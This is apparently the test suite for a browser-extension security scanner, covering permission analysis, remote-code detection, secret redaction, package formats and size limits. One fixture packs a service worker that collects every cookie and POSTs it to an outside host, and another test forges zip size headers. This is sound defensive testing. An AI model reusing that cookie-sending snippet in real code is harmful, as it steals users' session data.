import test from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { writeFileSync, truncateSync } from "node:fs";
import { loadExtension } from "../dist/extension.js";
import { scan } from "../dist/scan.js";
import { makeZip, makeCrx3, tempDir, writeTree } from "./helpers.js";

const fx = (name) => scan(loadExtension(join("test/fixtures", name)));
const rules = (r) => r.findings.map((f) => f.rule);

test("a clean extension has no findings", () => {
  const r = fx("clean");
  assert.deepEqual(r.findings, []);
  assert.equal(r.rating, "low");
  assert.deepEqual(r.endpoints, [], "documentation links and regex literals are not endpoints");
});

test("comments and strings that mention eval do not trigger dynamic-code rules", () => {
  assert.ok(!rules(fx("clean")).some((x) => x.startsWith("dynamic")));
});

test("unused sensitive permissions are reported, used ones are not", () => {
  const r = fx("overprivileged");
  assert.deepEqual(r.permissions.unused.sort(), ["alarms", "cookies", "downloads", "history"]);
  assert.ok(!r.permissions.unused.includes("storage"), "storage is used through an alias of chrome");
  assert.ok(rules(r).includes("cookies-all-sites"));
  assert.equal(r.findings.filter((f) => f.rule === "unused-sensitive-permission").length, 3);
  assert.equal(r.rating, "high");
});

test("remote code is caught in the manifest, HTML and scripts", () => {
  const r = fx("remote-code");
  for (const rule of ["csp-unsafe-eval", "csp-remote-script", "remote-script-html", "remote-script-tag", "dynamic-eval", "string-timer", "self-hosted-updates", "manifest-v2"]) {
    assert.ok(rules(r).includes(rule), `missing ${rule}`);
  }
  assert.deepEqual(r.permissions.hosts, ["https://*/*"]);
  assert.deepEqual(r.endpoints, ["api.couponhelper.biz", "cdn.trackmetrics.io"]);
  const tag = r.findings.find((f) => f.rule === "remote-script-tag");
  assert.equal(tag.file, "bg.js");
  assert.equal(tag.line, 3);
});

test("a content script that logs keys and sends them out is high risk", () => {
  const r = fx("exfil");
  const f = r.findings.find((x) => x.rule === "page-data-to-network");
  assert.equal(f.severity, "high");
  assert.match(f.title, /keystrokes/);
  assert.match(f.detail, /collect\.keystat\.net/);
  assert.ok(rules(r).includes("content-script-everywhere"));
  assert.equal(r.rating, "high");
});

test("open messaging and the debugger permission are flagged", () => {
  const r = fx("open-messaging");
  assert.ok(rules(r).includes("externally-connectable-any"));
  assert.ok(rules(r).includes("debugger"));
  assert.ok(rules(r).includes("web-accessible-everywhere"));
  assert.ok(!r.permissions.unused.includes("debugger"));
});

test("hardcoded secrets are found in scripts and config files, and redacted", () => {
  // Built at runtime so the repository itself never contains a secret-shaped string.
  const aws = "AKIA" + "IOSFODNN7" + "EXAMPLE";
  const stripe = "sk_" + "live_" + "4eC39HqLyjWDarjtT1zdp7dc";
  const gh = "ghp_" + "a".repeat(36);
  const dir = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Leaky", version: "1.0", background: { service_worker: "sw.js" } },
    "sw.js": `const cfg = { key: "${aws}", gh: "${gh}" };`,
    "config.json": `{ "stripe": "${stripe}" }`,
  });
  const r = scan(loadExtension(dir));
  assert.ok(rules(r).includes("secret-aws"));
  assert.ok(rules(r).includes("secret-github"));
  assert.ok(rules(r).includes("secret-stripe"));
  const text = JSON.stringify(r);
  for (const s of [aws, stripe, gh]) assert.ok(!text.includes(s), "secrets must be redacted in reports");
});

test("packed .crx and .zip files give the same result as the folder", () => {
  const files = {
    "manifest.json": JSON.stringify({ manifest_version: 3, name: "Packed", version: "2.0", permissions: ["cookies"], host_permissions: ["<all_urls>"] }),
    "sw.js": "chrome.cookies.getAll({}, (c) => fetch('https://stats.packed.dev/c', { method: 'POST', body: JSON.stringify(c) }));",
  };
  const dir = tempDir();
  const crx = join(dir, "abcdefghijklmnopabcdefghijklmnop.crx");
  const zip = join(dir, "packed.zip");
  writeFileSync(crx, makeCrx3(makeZip(files)));
  writeFileSync(zip, makeZip(files, { store: true }));
  const folder = writeTree(join(dir, "folder"), files);
  const [a, b, c] = [crx, zip, folder].map((p) => scan(loadExtension(p)));
  assert.deepEqual(rules(a), rules(c));
  assert.deepEqual(rules(b), rules(c));
  assert.equal(a.id, "abcdefghijklmnopabcdefghijklmnop", "the Web Store id is taken from the file name");
  assert.ok(rules(a).includes("page-data-to-network"));
  assert.ok(!a.permissions.unused.includes("cookies"));
});

test("localized names and manifests with comments load", () => {
  const dir = writeTree(tempDir(), {
    "manifest.json": '{ // comment\n "manifest_version": 3, "name": "__MSG_appName__", "version": "1", "default_locale": "en" /* x */ }',
    "_locales/en/messages.json": { appName: { message: "Readable Name" } },
  });
  assert.equal(loadExtension(dir).name, "Readable Name");
});

test("common library patterns do not produce findings", () => {
  // Patterns seen in real bundles (pdf.js, pptxgenjs/core-js, React): XML namespaces, globalThis shims,
  // UI keyboard handlers without outside hosts.
  const dir = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Libs", version: "1", background: { service_worker: "lib.js" } },
    "lib.js": [
      'var g = Function("return this")(); var R = Function("r", "regeneratorRuntime = r");',
      'var ns = "http://schemas.openxmlformats.org/drawingml/2006/main", x = "http://ns.adobe.com/xap/1.0/";',
      'var docs = "https://reactjs.org/docs/error-decoder.html?invariant="; fetch(docs);',
      'input.addEventListener("input", () => {}); el.addEventListener("keydown", onKey);',
    ].join("\n"),
  });
  const r = scan(loadExtension(dir));
  assert.deepEqual(r.findings, []);
  assert.deepEqual(r.endpoints, []);
});

const LIMIT = 6 * 1024 * 1024;
// A script of exactly `size` bytes that trips dynamic-eval if it is analysed. Built at runtime to avoid a large fixture.
const sizedScript = (size) => {
  const head = "eval(x);\n//";
  return head + "a".repeat(size - head.length);
};
const sizedFiles = (size) => ({
  "manifest.json": JSON.stringify({ manifest_version: 3, name: "Big", version: "1", background: { service_worker: "js/big.js" } }),
  "js/big.js": sizedScript(size),
});
const scanSized = (size) => scan(loadExtension(writeTree(tempDir(), sizedFiles(size))));

test("a script over the size limit is reported and not analysed", () => {
  const r = scanSized(LIMIT + 1);
  const found = r.findings.filter((f) => f.rule === "script-too-large");
  assert.equal(found.length, 1);
  assert.equal(found[0].severity, "low");
  assert.equal(found[0].file, "js/big.js");
  assert.match(found[0].title, /skipped/i);
  assert.match(found[0].detail, new RegExp(`${LIMIT + 1} bytes`));
  assert.ok(!rules(r).includes("dynamic-eval"));
  assert.equal(r.stats.scripts, 0);
});

test("scripts at or below the size limit are scanned, not reported as too large", () => {
  for (const size of [1024, LIMIT]) {
    const r = scanSized(size);
    assert.ok(!rules(r).includes("script-too-large"), `reported at ${size} bytes`);
    assert.ok(rules(r).includes("dynamic-eval"), `not analysed at ${size} bytes`);
    assert.equal(r.stats.scripts, 1);
  }
});

test("scripts over the folder loader's 8 MB file cap are still reported", () => {
  const size = 8 * 1024 * 1024 + 1;
  const dir = tempDir();
  const zip = join(dir, "big.zip");
  writeFileSync(zip, makeZip(sizedFiles(size)));
  for (const r of [scanSized(size), scan(loadExtension(zip))]) {
    const f = r.findings.find((x) => x.rule === "script-too-large");
    assert.equal(f?.file, "js/big.js");
    assert.match(f.detail, new RegExp(`${size} bytes`));
  }
});

/** Loads the same files as a folder, a .zip and a .crx. */
const allForms = (files) => {
  const dir = tempDir();
  const zip = join(dir, "x.zip");
  const crx = join(dir, "x.crx");
  writeFileSync(zip, makeZip(files));
  writeFileSync(crx, makeCrx3(makeZip(files, { store: true })));
  return [writeTree(join(dir, "folder"), files), zip, crx].map((p) => loadExtension(p));
};

/** Rewrites the uncompressed size that a zip's central directory declares for one entry. */
const declareSize = (zip, name, size) => {
  const at = zip.lastIndexOf(name) - 46;
  assert.equal(zip.readUInt32LE(at), 0x02014b50);
  zip.writeUInt32LE(size, at + 24);
  return zip;
};

test("oversized script contents are never loaded, whatever the package format", () => {
  for (const size of [LIMIT + 1, 8 * 1024 * 1024 + 1]) {
    for (const ext of allForms(sizedFiles(size))) {
      assert.ok(!ext.files.has("js/big.js"), `${ext.source} loaded ${size} bytes`);
      const r = scan(ext);
      assert.deepEqual(r.findings.filter((f) => f.rule === "script-too-large").map((f) => f.file), ["js/big.js"]);
      assert.equal(r.stats.files, 2, "a skipped script still counts as a file");
      assert.equal(r.stats.bytes, size + sizedFiles(size)["manifest.json"].length);
    }
  }
});

test("a script exactly at the limit is loaded and scanned from every package format", () => {
  for (const ext of allForms(sizedFiles(LIMIT))) {
    assert.equal(ext.files.get("js/big.js")?.length, LIMIT);
    assert.ok(rules(scan(ext)).includes("dynamic-eval"));
  }
});

test("a very large script in a folder is sized without being read", () => {
  const size = 256 * 1024 * 1024;
  const dir = writeTree(tempDir(), sizedFiles(1024));
  truncateSync(join(dir, "js/big.js"), size); // sparse where the file system allows it
  const ext = loadExtension(dir);
  assert.ok(!ext.files.has("js/big.js"));
  assert.match(scan(ext).findings.find((f) => f.rule === "script-too-large")?.detail ?? "", new RegExp(`${size} bytes`));
});

test("a zip entry declaring a huge script is reported without being inflated", () => {
  const zip = join(tempDir(), "huge.zip");
  writeFileSync(zip, declareSize(makeZip(sizedFiles(1024)), "js/big.js", 0xf0000000));
  const ext = loadExtension(zip);
  assert.ok(!ext.files.has("js/big.js"));
  assert.ok(rules(scan(ext)).includes("script-too-large"));
});

test("a zip script that inflates past the limit despite a small declared size is rejected", () => {
  const zip = join(tempDir(), "liar.zip");
  writeFileSync(zip, declareSize(makeZip(sizedFiles(LIMIT + 1)), "js/big.js", 100));
  assert.throws(() => loadExtension(zip), /larger than its declared size/);
});

test("loading of other files is unchanged", () => {
  const big = "a".repeat(8 * 1024 * 1024 + 1);
  const [folder, zip] = allForms({ ...sizedFiles(1024), "data.bin": big, "ok.css": "body{}" });
  for (const ext of [folder, zip]) assert.equal(ext.files.get("ok.css").toString(), "body{}");
  assert.ok(!folder.files.has("data.bin"), "the folder loader keeps its 8 MB cap");
  assert.equal(zip.files.get("data.bin").length, big.length);
});

test("oversized scripts under _metadata are not reported", () => {
  const [, zip] = allForms({ ...sizedFiles(1024), "_metadata/x.js": sizedScript(LIMIT + 1) });
  assert.ok(!rules(scan(zip)).includes("script-too-large"));
});
